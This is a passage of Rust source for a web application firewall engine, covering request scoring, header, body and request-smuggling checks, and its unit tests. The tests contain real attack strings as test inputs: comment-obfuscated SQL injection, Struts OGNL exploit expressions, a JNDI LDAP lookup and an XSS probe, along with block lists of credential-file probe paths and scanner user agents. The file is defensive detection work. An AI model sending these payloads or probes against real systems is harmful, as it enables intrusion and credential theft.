            ..Assessment::default()
        };
        self.assess_head(&mut a, req, &excluded, threshold);
        self.assess_body(&mut a, req, &excluded, threshold);
        a
    }

    /// The whole-request exclusions matching the request's path and host, by
    /// index. Almost always none, and when the operator has configured none
    /// this costs a length check.
    fn exclusions_for(&self, req: &WafRequest<'_>) -> Vec<usize> {
        self.matching_exclusions(req, false)
    }

    /// The exclusions scoped to query arguments that match the request's path
    /// and host, by index: read in [`Self::assess_head`]'s path and query.
    fn arg_exclusions_for(&self, req: &WafRequest<'_>) -> Vec<usize> {
        self.matching_exclusions(req, true)
    }

    fn matching_exclusions(&self, req: &WafRequest<'_>, scoped: bool) -> Vec<usize> {
        if self.exclusions.is_empty() {
            return Vec::new();
        }
        let host = request_host(req);
        self.exclusions
            .iter()
            .enumerate()
            .filter(|(_, e)| {
                e.args.is_empty() != scoped
                    && e.path.is_match(req.path)
                    && e.host
                        .as_ref()
                        .is_none_or(|re| host.is_some_and(|h| re.is_match(h)))
            })
            .map(|(i, _)| i)
            .collect()
    }

    fn exclusion_refs(&self, indexes: &[usize]) -> Vec<&CompiledExclusion> {
        indexes.iter().map(|&i| &self.exclusions[i]).collect()
    }

    /// Everything but the body: anomalies, probe paths, the user agent, the
    /// path and query, the headers.
    fn assess_head(
        &self,
        a: &mut Assessment,
        req: &WafRequest<'_>,
        excluded: &[&CompiledExclusion],
        threshold: u32,
    ) {
        // --- Structural anomalies (smuggling, header injection) --------------
        a.scanning = "request".into();
        if self.config.request_anomaly {
            self.check_anomalies(a, req, excluded, threshold);
        }

        // --- Scanner/reconnaissance probe paths ------------------------------
        // Path-only: the path itself is the signal, and matching these strings
        // in a query or body would fire on our own security documentation.
        a.scanning = "path".into();
        if a.score < threshold {
            // The path as sent and as the origin serves it: percent-encoded
            // unreserved characters decoded, dot segments resolved, slashes
            // merged (crate::path_canon), so `/%2eenv` is the `/.env` it
            // names. Each rule counts once.
            let canonical = crate::path_canon::canonical_path(req.path, PROBE_PATH_CANON);
            let mut matched: Vec<usize> = self.path_set.matches(req.path).into_iter().collect();
            if canonical != req.path {
                for m in self.path_set.matches(&canonical) {
                    if !matched.contains(&m) {
                        matched.push(m);
                    }
                }
            }
            for set_idx in matched {
                let idx = self.path_map[set_idx];
                if self.is_excluded(excluded, idx) {
                    continue;
                }
                debug!("WAF scanner probe: {} on {}", self.rules[idx].id, req.path);
                if self.record(a, idx, threshold) {
                    break;
                }
            }
        }

        // --- User-Agent ------------------------------------------------------
        if a.score < threshold && !req.skip_bot_ua_check && self.config.block_scanner_uas {
            a.scanning = "user-agent".into();
            self.check_user_agent(a, req, excluded, threshold);
        }

        // --- Path and query --------------------------------------------------
        // An exclusion scoped to query arguments lifts its rules from those
        // arguments' values alone: the path and the rest of the query are read
        // by every rule, each lifted value by the rules its exclusions leave.
        if a.score < threshold {
            let scoped = if req.query.is_empty() {
                Vec::new()
            } else {
                self.arg_exclusions_for(req)
            };
            let scoped = self.exclusion_refs(&scoped);
            let (kept, lifted) = split_query(req.query, |name| {
                scoped.iter().any(|e| e.args.iter().any(|n| n == name))
            });
            let target = if kept.is_empty() {
                req.path.to_string()
            } else {
                format!("{}?{}", req.path, kept)
            };
            a.scanning = if kept.is_empty() {
                "path"
            } else {
                "path+query"
            }
            .into();
            self.scan_payload(a, &target, excluded, Filter::ALL, usize::MAX, threshold);
            for (name, value) in lifted {
                if a.score >= threshold {
                    break;
                }
                let mut leave: Vec<&CompiledExclusion> = excluded.to_vec();
                leave.extend(
                    scoped
                        .iter()
                        .copied()
                        .filter(|e| e.args.iter().any(|n| n == &name)),
                );
                a.scanning = format!("query:{name}");
                self.scan_payload(a, value, &leave, Filter::ALL, usize::MAX, threshold);
            }
        }

        // --- Headers ----------------------------------------------------------
        if a.score < threshold {
            self.scan_headers(a, req, excluded, threshold);
        }
    }

    /// The body, when the request has one in hand.
    fn assess_body(
        &self,
        a: &mut Assessment,
        req: &WafRequest<'_>,
        excluded: &[&CompiledExclusion],
        threshold: u32,
    ) {
        if a.score < threshold {
            if let Some(body) = req.body {
                a.scanning = "body".into();
                let content_encoding = crate::request_encoding::content_encoding(req.headers);
                let content_encoding = content_encoding.as_deref();
                let content_type = req
                    .headers
                    .get("content-type")
                    .and_then(|v| v.to_str().ok());
                self.scan_body(a, body, content_encoding, content_type, excluded, threshold);
            }
        }
    }

    /// Turn an assessment into a verdict, updating the verdict counters.
    fn verdict(&self, a: &Assessment, block_mode: bool, threshold: u32, path: &str) -> WafVerdict {
        let Some(idx) = a.top else {
            self.stats.allowed.fetch_add(1, Ordering::Relaxed);
            return WafVerdict::Allow;
        };

        let rule_meta = &self.rules[idx];
        // Keep the historical `category:identifier` shape so operator log
        // filters written against the old engine still select the same lines.
        let rule = format!("{}:{}", rule_meta.category.as_str(), rule_meta.id);
        let severity = rule_meta.severity;

        if a.score < threshold {
            // Matched, but not enough corroboration to act on. Recorded in the
            // per-rule counters so a rule that only ever contributes below
            // threshold is visible for tuning, but the request is served.
            debug!(
                "WAF below threshold: rule={} score={}/{} path={}",
                rule, a.score, threshold, path
            );
            self.stats.allowed.fetch_add(1, Ordering::Relaxed);
            return WafVerdict::Allow;
        }

        if block_mode {
            self.stats.blocked.fetch_add(1, Ordering::Relaxed);
            WafVerdict::Block {
                rule,
                severity,
                score: a.score,
                matched: a.matched,
                location: a.top_location.clone(),
                audit: true,
            }
        } else {
            self.stats.detected.fetch_add(1, Ordering::Relaxed);
            WafVerdict::Detect {
                rule,
                severity,
                score: a.score,
                matched: a.matched,
                location: a.top_location.clone(),
                audit: true,
            }
        }
    }

    /// Count one rule match. Returns true once the assessment has reached the
    /// blocking threshold, so callers can stop scanning.
    fn record(&self, a: &mut Assessment, idx: usize, threshold: u32) -> bool {
        // A rule that matches in several decoded forms of the same input is one
        // finding, not several; counting it twice would let a single pattern
        // reach a threshold meant to require corroboration.
        if a.seen.contains(&idx) {
            return a.score >= threshold;
        }
        a.seen.push(idx);

        if !a.explain {
            if let Some(counter) = self.stats.per_rule.get(idx) {
                counter.fetch_add(1, Ordering::Relaxed);
            }
        }

        let rule = &self.rules[idx];
        a.score = a.score.saturating_add(rule.severity.score());
        a.matched += 1;
        if a.top_severity.is_none_or(|s| rule.severity > s) {
            a.top = Some(idx);
            a.top_severity = Some(rule.severity);
            a.top_location.clone_from(&a.scanning);
        }
        a.score >= threshold
    }

    fn is_excluded(&self, excluded: &[&CompiledExclusion], idx: usize) -> bool {
        if excluded.is_empty() {
            return false;
        }
        let rule = &self.rules[idx];
        excluded.iter().any(|e| {
            e.rules.iter().any(|r| r == &rule.id)
                || e.categories
                    .iter()
                    .any(|c| c.eq_ignore_ascii_case(rule.category.as_str()))
        })
    }

    /// Scan one input, and every decoded form of it, against the payload rules.
    fn scan_payload(
        &self,
        a: &mut Assessment,
        raw: &str,
        excluded: &[&CompiledExclusion],
        filter: Filter,
        max_bytes: usize,
        threshold: u32,
    ) -> bool {
        if raw.is_empty() || self.payload_set.is_empty() {
            return false;
        }
        let input = truncate_on_char_boundary(raw, max_bytes);
        for variant in decode_variants(input, self.config.max_decode_passes) {
            for set_idx in self.payload_set.matches(&variant) {
                let idx = self.payload_map[set_idx];
                if !filter.allows(self.rules[idx].category) || self.is_excluded(excluded, idx) {
                    continue;
                }
                if self.record(a, idx, threshold) {
                    return true;
                }
            }
        }
        false
    }

    /// Apply the User-Agent rules, including the presence checks.
    fn check_user_agent(
        &self,
        a: &mut Assessment,
        req: &WafRequest<'_>,
        excluded: &[&CompiledExclusion],
        threshold: u32,
    ) {
        // Protocol probes (HTTP/3 checkers, uptime monitors, Alt-Svc validators)
        // send `HEAD /` with no User-Agent and were wrongly caught by the
        // missing-UA rule, which made third-party HTTP/3 checkers report this
        // server as not supporting QUIC. A HEAD on the root path returns headers
        // only — no body, no data exposed, nothing an attacker can act on — so
        // exempting exactly that one shape restores protocol discoverability
        // without loosening the rule for the scanning traffic it exists to stop
        // (which targets specific paths with GET/POST).
        let is_root_protocol_probe = req.method.eq_ignore_ascii_case("HEAD") && req.path == "/";

        // Read lossily, like every other header: a name with one octet outside
        // visible ASCII is still the name the client gave.
        let ua = req
            .headers
            .get("user-agent")
            .map(|v| String::from_utf8_lossy(v.as_bytes()));

        match ua.as_deref() {
            // No User-Agent header at all.
            None => {
                if !is_root_protocol_probe {
                    let idx = self.ua_meta_base;
                    if !self.is_excluded(excluded, idx) && !self.lets_through(req, idx) {
                        debug!("WAF blocked missing User-Agent");
                        self.record(a, idx, threshold);
                    }
                }
            }
            // Header present but blank — `curl -H 'User-Agent:'` sends Some("").
            Some(v) if v.trim().is_empty() => {
                if !is_root_protocol_probe {
                    let idx = self.ua_meta_base + 1;
                    if !self.is_excluded(excluded, idx) && !self.lets_through(req, idx) {
                        debug!("WAF blocked empty User-Agent");
                        self.record(a, idx, threshold);
                    }
                }
            }
            Some(v) => {
                for set_idx in self.ua_set.matches(v) {
                    let idx = self.ua_map[set_idx];
                    if self.is_excluded(excluded, idx) || self.lets_through(req, idx) {
                        continue;
                    }
                    debug!("WAF scanner UA {}: {}", self.rules[idx].id, v);
                    if self.record(a, idx, threshold) {
                        return;
                    }
                }
            }
        }
    }

    /// Whether a credentialed programmatic client passes user-agent rule `idx`.
    fn lets_through(&self, req: &WafRequest<'_>, idx: usize) -> bool {
        req.generic_client_allowed && self.programmatic_client[idx]
    }

    /// Scan request headers.
    ///
    /// Every header is scanned except an explicit skip list. The engine used to
    /// scan four — user-agent, referer, cookie and x-forwarded-for — while its
    /// own comment claimed it covered `X-*` headers, so a payload in `Origin`,
    /// `X-Forwarded-Host` or any custom header reached the origin uninspected.
    fn scan_headers(
        &self,
        a: &mut Assessment,
        req: &WafRequest<'_>,
        excluded: &[&CompiledExclusion],
        threshold: u32,
    ) {
        if !self.config.scan_all_headers {
            return;
        }
        for (name, value) in req.headers.iter() {
            let name_str = name.as_str();
            if HEADERS_NEVER_SCANNED.contains(&name_str) {
                continue;
            }
            // Lossy, as a body is read: a value is text to whatever parses it
            // next whether or not every octet of it is visible ASCII.
            let v = String::from_utf8_lossy(value.as_bytes());
            let filter = if HEADERS_SSRF_EXEMPT.contains(&name_str) {
                Filter::NO_SSRF
            } else {
                Filter::ALL
            };
            a.scanning = format!("header:{name_str}");
            if self.scan_payload(
                a,
                &v,
                excluded,
                filter,
                self.config.max_header_scan_bytes,
                threshold,
            ) {
                debug!("WAF hit on header {}", name_str);
                return;
            }
        }
    }

    /// Scan a buffered request body.
    ///
    /// Decoding is lossy on purpose. The previous implementation used
    /// `std::str::from_utf8` on a slice cut at `max_body_scan_bytes`: a
    /// multi-byte character straddling that cut made the conversion fail and the
    /// **entire body** went uninspected, and any body that was not valid UTF-8
    /// was never inspected at all.
    fn scan_body(
        &self,
        a: &mut Assessment,
        body: &[u8],
        content_encoding: Option<&str>,
        content_type: Option<&str>,
        excluded: &[&CompiledExclusion],
        threshold: u32,
    ) {
        if body.is_empty() {
            return;
        }

        // If the body is compression-encoded, decompress first and treat the
        // decompressed bytes as the thing to inspect as text. Scanning the raw
        // compressed bytes as text is not just useless (a gzipped `<script>` is
        // entropy) — it is a false-positive source: a DEFLATE stream contains
        // stray NULs and control bytes that trip binary-ish rules such as the
        // null-byte traversal rule. So: byte-signatures always run on the raw
        // bytes (they look for exact binary headers, unaffected by entropy),
        // but the text scan runs on the decompressed form when there is one,
        // and on the raw form otherwise.
        let decompressed = content_encoding
            .filter(|_| self.config.decode_compressed_body)
            .and_then(|enc| {
                decompress_bounded(body, enc, self.config.max_decompressed_body_bytes)
                    .filter(|d| !d.is_empty() && d.as_slice() != body)
            });

        // 1. Binary signatures on the raw bytes (Java/pickle headers).
        if self.scan_body_signatures(a, body, excluded, threshold) {
            return;
        }

        // 2. Text scan — on the decompressed body if we have one, else the raw.
        let text_target: &[u8] = decompressed.as_deref().unwrap_or(body);
        if let Some(enc) = content_encoding {
            if decompressed.is_some() {
                debug!(
                    "WAF scanning decompressed body ({} bytes, enc={})",
                    text_target.len(),
                    enc
                );
            }
        }
        // A body whose declared type is binary (a DNS message over HTTPS, an
        // octet stream, an image, a protocol buffer) is not text: its NULs and
        // control bytes are data, and the text rules read them as attacks
        // (PQW-TRAV-005 is a bare NUL, so every binary POST was "path
        // traversal"). The byte signatures above have run on it; CRS keeps
        // its own content-type allowlist (920420), so a route that does not
        // take the type still refuses it.
        if content_type.is_some_and(is_binary_media_type) && decompressed.is_none() {
            debug!(
                "WAF: binary body ({}), text rules not run",
                content_type.unwrap_or("")
            );
            return;
        }

        // A multipart body is not one text document: the file parts are opaque
        // binary. Narrow the text scan to the parts that actually carry text.
        let multipart_view = content_type
            .and_then(multipart_boundary)
            .map(|b| multipart_text_view(text_target, &b));
        if multipart_view.is_some() {
            debug!("WAF scanning multipart text parts only");
        }
        let text_target: &[u8] = multipart_view.as_deref().unwrap_or(text_target);

        self.scan_body_text(a, text_target, excluded, threshold);
    }

    /// Binary signature scan (exact byte headers) on a raw body slice.
    fn scan_body_signatures(
        &self,
        a: &mut Assessment,
        body: &[u8],
        excluded: &[&CompiledExclusion],
        threshold: u32,
    ) -> bool {
        if !self.config.deserialization {
            return false;
        }
        let limited = &body[..self.body_scan_len(body.len())];
        for (n, (_, _, needle)) in BYTE_SIGNATURES.iter().enumerate() {
            let idx = self.byte_sig_base + n;
            if self.is_excluded(excluded, idx) {
                continue;
            }
            if memchr::memmem::find(limited, needle).is_some() {
                debug!("WAF body byte signature {}", self.rules[idx].id);
                if self.record(a, idx, threshold) {
                    return true;
                }
            }
        }
        false
    }

    /// Text (regex) scan on a raw-or-decompressed body slice.
    fn scan_body_text(
        &self,
        a: &mut Assessment,
        body: &[u8],
        excluded: &[&CompiledExclusion],
        threshold: u32,
    ) {
        if !self.config.scan_json_body {
            return;
        }
        // The whole body, a window at a time: a rule is matched against text
        // of a bounded length whatever the body's, and each window repeats
        // the end of the one before, so what lies across a boundary is whole
        // in one of them. A rule counts once however many windows hold it.
        let limited = &body[..self.body_scan_len(body.len())];
        let mut start = 0;
        loop {
            let end = limited.len().min(start + BODY_WINDOW);
            let text = String::from_utf8_lossy(&limited[start..end]);
            if self.scan_payload(a, &text, excluded, Filter::BODY, usize::MAX, threshold) {
                debug!("WAF hit in request body");
                return;
            }
            if end == limited.len() {
                return;
            }
            start = end - BODY_WINDOW_OVERLAP;
        }
    }

    /// How much of a body of `len` bytes is inspected: all of it, or its
    /// first `waf.max_body_scan_bytes` where an operator has set that.
    fn body_scan_len(&self, len: usize) -> usize {
        match self.config.max_body_scan_bytes {
            0 => len,
            most => len.min(most),
        }
    }

    /// Structural request anomalies that no regex can express.
    fn check_anomalies(
        &self,
        a: &mut Assessment,
        req: &WafRequest<'_>,
        excluded: &[&CompiledExclusion],
        threshold: u32,
    ) {
        let hit = |n: usize, a: &mut Assessment| -> bool {
            let idx = self.anomaly_base + n;
            if self.is_excluded(excluded, idx) {
                return false;
            }
            debug!(
                "WAF request anomaly {}: {}",
                ANOMALY_RULES[n].0, ANOMALY_RULES[n].2
            );
            self.record(a, idx, threshold)
        };

        // Request smuggling: a second Content-Length, or Content-Length beside
        // Transfer-Encoding, means two parsers in the chain can disagree about
        // where this request ends.
        let cls: Vec<std::borrow::Cow<'_, str>> = req
            .headers
            .get_all("content-length")
            .iter()
            .map(|v| String::from_utf8_lossy(v.as_bytes()))
            .collect();
        if cls.len() > 1 && cls.iter().any(|v| v.trim() != cls[0].trim()) && hit(0, a) {
            return;
        }

        let tes: Vec<std::borrow::Cow<'_, str>> = req
            .headers
            .get_all("transfer-encoding")
            .iter()
            .map(|v| String::from_utf8_lossy(v.as_bytes()))
            .collect();
        if !tes.is_empty() && !cls.is_empty() && hit(1, a) {
            return;
        }
        // "chunked" is the only transfer coding this proxy speaks. Anything
        // else — a list, padding, a different case-folded spelling with
        // trailing junk — is an attempt to have one hop honour it and another
        // ignore it.
        if (tes.len() > 1
            || tes
                .iter()
                .any(|v| !v.trim().eq_ignore_ascii_case("chunked")))
            && hit(2, a)
        {
            return;
        }

        // Control characters in a header value split the header block for any
        // downstream parser that is more permissive than this one.
        if req.headers.values().any(|v| {
            v.as_bytes()
                .iter()
                .any(|&b| (b < 0x20 && b != b'\t') || b == 0x7f)
        }) && hit(3, a)
        {
            return;
        }

        // Diagnostic methods reflect the request back and are never needed here.
        if matches!(
            req.method.to_ascii_uppercase().as_str(),
            "TRACE" | "TRACK" | "DEBUG"
        ) && hit(4, a)
        {
            return;
        }

        if req.headers.len() > self.config.max_header_count && hit(5, a) {
            return;
        }

        let hosts: Vec<std::borrow::Cow<'_, str>> = req
            .headers
            .get_all("host")
            .iter()
            .map(|v| String::from_utf8_lossy(v.as_bytes()))
            .collect();
        // A Host containing a space, slash or userinfo marker is an attempt at
        // routing or cache confusion, not a hostname.
        if hosts
            .iter()
            .any(|h| h.contains(['/', ' ', '\t', '@', '\\']))
            && hit(6, a)
        {
            return;
        }
        if hosts.len() > 1 {
            hit(7, a);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::WafExclusion;
    use axum::http::HeaderMap;

    fn config() -> WafConfig {
        WafConfig {
            enabled: true,
            block_scanner_uas: true,
            ..Default::default()
        }
    }

    fn engine() -> WafEngine {
        WafEngine::new(&config())
    }

    /// SQL keywords hidden in comments, as sqlmap's tamper scripts hide them,
    /// are blocked in a form body at the production threshold: the first is
    /// the request that reached /admin/ on 2026-10-21 (06:39 UTC, an automated
    /// scanner), form-encoded as a browser posts it. Ordinary form posts that
    /// carry comments, "or" and "select" still pass.
    #[test]
    fn sql_keywords_hidden_in_comments_are_blocked() {
        let engine = WafEngine::new(&WafConfig {
            enabled: true,
            anomaly_threshold: 5,
            ..Default::default()
        });
        let mut headers = browser_headers();
        headers.insert(
            "content-type",
            "application/x-www-form-urlencoded".parse().unwrap(),
        );
        let post = |body: &str| {
            engine.inspect(&WafRequest {
                method: "POST",
                path: "/admin/",
                query: "",
                headers: &headers,
                body: Some(body.as_bytes()),
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            })
        };
        for body in [
            // As sent: versionedmorekeywords around OR, a hex tautology
            "csrf_token=abc&username=%27+%2F*%2150000oR*%2F+%28%28%280x67%3D0x67%29%29%29--+-&password=x",
            "csrf_token=abc&username=%27+%2F%2A%2150000oR%2A%2F+%28%28%280x67%3D0x67%29%29%29--+-&password=x",
            // versionedkeywords
            "q=1+%2F*%21UNION*%2F+%2F*%21SELECT*%2F+1%2C2%2C3",
            // versionedmorekeywords
            "q=1+%2F*%2150000UNION*%2F+%2F*%2150000SELECT*%2F+1%2C2",
            // space2comment
            "q=1%2F**%2FUNION%2F**%2FSELECT%2F**%2Fpassword%2F**%2FFROM%2F**%2Fusers",
            // halfversionedmorekeywords
            "q=%27+%2F*%210OR*%2F+1%3D1--+-",
        ] {
            let v = post(body);
            assert!(blocked(&v), "{body}: {v:?}");
        }
        for body in [
            "username=jane&password=correct+horse+battery+staple",
            "comment=I+said+%2F*+nothing+*%2F+about+it%2C+or+did+I%3F",
            "q=select+your+plan+or+call+us",
            "code=int+a+%3D+1%3B+%2F*+note+*%2F+return+a%3B",
        ] {
            let v = post(body);
            assert!(!blocked(&v), "{body}: {v:?}");
        }
    }

    #[test]
    fn sql_comments_read_as_mysql_reads_them() {
        assert_eq!(
            sql_comment_normalize("' /*!50000oR*/ (((0x67=0x67)))-- -"),
            "'  oR  (((0x67=0x67)))-- -"
        );
        assert_eq!(
            sql_comment_normalize("1/**/UNION/**/SELECT"),
            "1 UNION SELECT"
        );
        assert_eq!(sql_comment_normalize("a /* open"), "a /* open");
        assert_eq!(sql_comment_normalize("no comments"), "no comments");
    }

    /// PQW-JNDI-007 still catches OGNL as it is actually sent, with the
    /// expression syntax the tightened pattern now requires.
    #[test]
    fn pqw_jndi_007_matches_real_ognl_payloads() {
        let engine = WafEngine::new(&WafConfig {
            enabled: true,
            anomaly_threshold: 1,
            ..Default::default()
        });
        let mut headers = browser_headers();
        headers.insert(
            "content-type",
            "application/x-www-form-urlencoded".parse().unwrap(),
        );
        for payload in [
            // S2-045
            "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):1)}",
            // S2-057
            "${(#ct=#request['struts.valueStack'].context).(#cr=#ct['com.opensymphony.xwork2.ActionContext.container']).(#ou=#cr.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))}",
            "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))",
        ] {
            let body = format!("q={payload}");
            let verdict = engine.inspect(&WafRequest {
                method: "POST",
                path: "/search",
                query: "",
                headers: &headers,
                body: Some(body.as_bytes()),
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            });
            assert!(!matches!(verdict, WafVerdict::Allow), "{payload}: {verdict:?}");
        }
    }

    /// No rule may match random base64. Cryptographic material is random
    /// base64, and it is most of what /encrypt, /decrypt and /keys carry: a
    /// rule that can match it blocks a random share of legitimate requests,
    /// more often the larger the keys. PQW-JNDI-007 matched a bare `ognl`,
    /// case-insensitive, and a 403 met pq3-stack, max-secure-hybrid-transition
    /// and lattice-code-hybrid from outside while the local health check -- whose
    /// address the WAF skips -- reported every algorithm healthy.
    ///
    /// Any single match counts (threshold 1), over ~24 MB of seeded base64 in
    /// JSON bodies shaped like /encrypt's, each under the body-scan limit.
    #[test]
    fn no_rule_matches_random_base64() {
        use base64::Engine as _;
        use rand::{Rng, SeedableRng};

        let engine = WafEngine::new(&WafConfig {
            enabled: true,
            anomaly_threshold: 1,
            ..Default::default()
        });
        let mut headers = browser_headers();
        headers.insert("content-type", "application/json".parse().unwrap());
        let mut rng = rand::rngs::StdRng::seed_from_u64(0x9E37_79B9_7F4A_7C15);
        let mut raw = vec![0u8; 45_000];
        for i in 0..400 {
            rng.fill_bytes(&mut raw);
            let b64 = base64::engine::general_purpose::STANDARD.encode(&raw);
            let body = format!(r#"{{"algorithm":"classical","data":"{b64}"}}"#);
            let verdict = engine.inspect(&WafRequest {
                method: "POST",
                path: "/encrypt",
                query: "",
                headers: &headers,
                body: Some(body.as_bytes()),
                skip_bot_ua_check: false,
                generic_client_allowed: false,
                mode_override: None,
                version: None,
                authority: None,
            });
            assert!(
                matches!(verdict, WafVerdict::Allow),
                "body {i} of random base64: {verdict:?}"
            );
        }
    }

    /// `explain` reports every rule, not only those before the threshold,
    /// and leaves the enforcement counters alone.
    #[test]
    fn explain_reports_every_rule_without_counting() {
        let engine = engine();
        let headers = browser_headers();
        let body = b"' OR 1=1 -- ; <script>alert(1)</script> ${jndi:ldap://x/a}";
        let request = WafRequest {
            body: Some(body),
            ..req("POST", "/", &headers)
        };
        let before = engine.stats();
        let e = engine.explain(&request);
        let after = engine.stats();

        let categories: std::collections::BTreeSet<&str> =
            e.matches.iter().map(|m| m.category).collect();
        assert!(categories.contains("sqli"), "{categories:?}");
        assert!(categories.contains("xss"), "{categories:?}");
        assert!(categories.contains("jndi"), "{categories:?}");
        assert!(e.score >= e.threshold && e.would_block);
        assert_eq!(e.score, e.matches.iter().map(|m| m.score).sum::<u32>());
        assert_eq!(before.inspected, after.inspected);
        assert_eq!(before.blocked, after.blocked);
        assert!(after.rules.is_empty(), "explain counted rule hits");

        // Enforcement stops at the threshold and counts the request.
        assert!(matches!(engine.inspect(&request), WafVerdict::Block { .. }));
        assert_eq!(engine.stats().inspected, before.inspected + 1);
    }

    #[test]
    fn explain_on_a_clean_request_matches_nothing() {
        let headers = browser_headers();
        let e = engine().explain(&req("GET", "/docs/", &headers));
        assert!(e.matches.is_empty());
        assert_eq!(e.score, 0);
        assert!(!e.would_block);
    }

    fn req<'a>(method: &'a str, path: &'a str, headers: &'a HeaderMap) -> WafRequest<'a> {
        WafRequest {
            method,
            path,
            query: "",
            headers,
            body: None,
            skip_bot_ua_check: false,
            generic_client_allowed: false,
            mode_override: None,
            version: None,
            authority: None,
        }
    }

    /// A probe path percent-encoded, or spelled with dot segments, is the path
    /// it names to the probe rules, as it is to the router and the origin
    #[test]
    fn an_encoded_probe_path_is_the_probe() {
        let engine = engine();
        let headers = browser_headers();
        for path in [
            "/.env",
            "/%2eenv",
            "/.%65nv",
            "/%2Eenv",
            "/x/../.env",
            "/.git/config",
            "/%2egit/config",
            "//%2egit//config",
        ] {
            let v = engine.inspect(&req("GET", path, &headers));
            assert!(blocked(&v), "{path}: got {}", rule_of(&v));
        }
        let v = engine.inspect(&req("GET", "/environment/", &headers));
        assert!(!blocked(&v), "an ordinary path: got {}", rule_of(&v));
    }

    /// What an AI or automation platform answers on (n8n, Langflow, Flowise,
    /// Dify) and the files that hold an MCP server's or a deployment's keys
    /// are probes, from any client; the paths beside them are not
    #[test]
    fn ai_and_automation_platform_probes_are_refused() {
        let engine = engine();
        let headers = browser_headers();
        for path in [
            "/api/v1/workflows",
            "/api/v1/credentials",
            "/rest/workflows/1",
            "/api/v1/executions",
            "/api/v1/flows",
            "/api/v1/chatflows",
            "/api/v1/apikey",
            "/console/api/apps",
            "/mcp.json",
            "/.mcp.json",
            "/.cursor/mcp.json",
            "/claude_desktop_config.json",
            "/railway.json",
            "/railway.toml",
            "/fly.toml",
            "/render.yaml",
        ] {
            let v = engine.inspect(&req("GET", path, &headers));
            assert!(blocked(&v), "{path}: got {}", rule_of(&v));
        }
        for path in [
            "/docs/workflows/",
            "/api/v1/flowsheet",
            "/api/v2/workflows",
            "/blog/mcp-servers/",
            "/console/",
            "/fly.html",
        ] {
            let v = engine.inspect(&req("GET", path, &headers));
            assert!(!blocked(&v), "{path}: got {}", rule_of(&v));
        }
    }

    /// A request shaped like a real browser's, used to prove the added header
    /// and body coverage did not turn ordinary traffic into 403s.
    fn browser_headers() -> HeaderMap {
        let mut h = HeaderMap::new();
        h.insert("user-agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36".parse().unwrap());
        h.insert(
            "accept",
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
                .parse()
                .unwrap(),
        );
        h.insert("accept-language", "en-US,en;q=0.9".parse().unwrap());
        h.insert(
            "accept-encoding",
            "gzip, deflate, br, zstd".parse().unwrap(),
        );
        h.insert("referer", "https://pqcrypta.com/pqcproxy/".parse().unwrap());
        h.insert("origin", "https://pqcrypta.com".parse().unwrap());
        h.insert("cookie", "session=6f1b2c9a4e; consent=1".parse().unwrap());
        h.insert("host", "pqcrypta.com".parse().unwrap());
        h.insert("sec-fetch-mode", "navigate".parse().unwrap());
        h.insert("x-forwarded-for", "203.0.113.9, 127.0.0.1".parse().unwrap());
        h
    }

    fn blocked(v: &WafVerdict) -> bool {
        matches!(v, WafVerdict::Block { .. })
    }

    fn rule_of(v: &WafVerdict) -> String {
        match v {
            WafVerdict::Block { rule, .. } | WafVerdict::Detect { rule, .. } => rule.clone(),
            WafVerdict::Allow => String::from("<allow>"),
        }
    }

    // ------------------------------------------------------------------
    // Credentialed programmatic clients (allow_credentialed_clients)
    // ------------------------------------------------------------------

    /// Presence is all the WAF checks, so any non-empty value will do.
    const TEST_KEY: &str = "k";

    fn credentialed(headers: &HeaderMap, route_allows: bool) -> WafVerdict {
        engine().inspect(&WafRequest {
            generic_client_allowed: route_allows && carries_credential(headers),
            ..req("GET", "/info/classical", headers)
        })
    }

    /// A documented `curl -H 'X-API-Key: …'` reaches an API route that
    /// allows credentialed clients; the same curl without a key does not.
    #[test]
    fn curl_with_a_credential_passes_where_the_route_allows_it() {
        let mut headers = HeaderMap::new();
        headers.insert("user-agent", "curl/8.5.0".parse().unwrap());
        assert!(
            blocked(&credentialed(&headers, true)),
            "no credential: still blocked"
        );
        headers.insert("x-api-key", TEST_KEY.parse().unwrap());
        assert!(matches!(credentialed(&headers, true), WafVerdict::Allow));
        assert!(
            blocked(&credentialed(&headers, false)),
            "a route without allow_credentialed_clients keeps blocking curl"
        );
    }

    /// Bearer tokens count, any case of the scheme; an empty one does not.
    #[test]
    fn bearer_tokens_count_as_credentials() {
        let mut headers = HeaderMap::new();
        headers.insert("user-agent", "python-requests/2.32.3".parse().unwrap());
        headers.insert("authorization", "bearer eyJ.a.b".parse().unwrap());
        assert!(matches!(credentialed(&headers, true), WafVerdict::Allow));
        headers.insert("authorization", "Bearer   ".parse().unwrap());
        assert!(blocked(&credentialed(&headers, true)));
        headers.insert("authorization", "Basic dXNlcjpwYXNz".parse().unwrap());
        assert!(blocked(&credentialed(&headers, true)));
    }

    /// SDKs that send no User-Agent pass with a credential.
    #[test]
    fn missing_user_agent_with_a_credential_passes() {
        let mut headers = HeaderMap::new();
        headers.insert("x-api-key", TEST_KEY.parse().unwrap());
        assert!(matches!(credentialed(&headers, true), WafVerdict::Allow));
    }

    /// A credential header is not a pass for attack tools, scrapers or
    /// headless browsers.
    #[test]
    fn scanners_stay_blocked_with_a_credential() {
        for ua in [
            "sqlmap/1.8",
            "Nuclei - Open-source project",
            "Scrapy/2.11",
            "HeadlessChrome/120",
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("user-agent", ua.parse().unwrap());
            headers.insert("x-api-key", TEST_KEY.parse().unwrap());
            assert!(
                blocked(&credentialed(&headers, true)),
                "{ua} must stay blocked"
            );
        }
    }

    /// A route admitting programmatic clients (allow_programmatic_clients, the
    /// scanner APIs' published datasets and timelines) lets curl, the Python
    /// clients and an SDK sending no User-Agent through without a key, and
    /// keeps blocking attack tools, scrapers and headless browsers, which
    /// skip_bot_blocking let through as well.
    #[test]
    fn programmatic_routes_admit_scripts_and_not_scanners() {
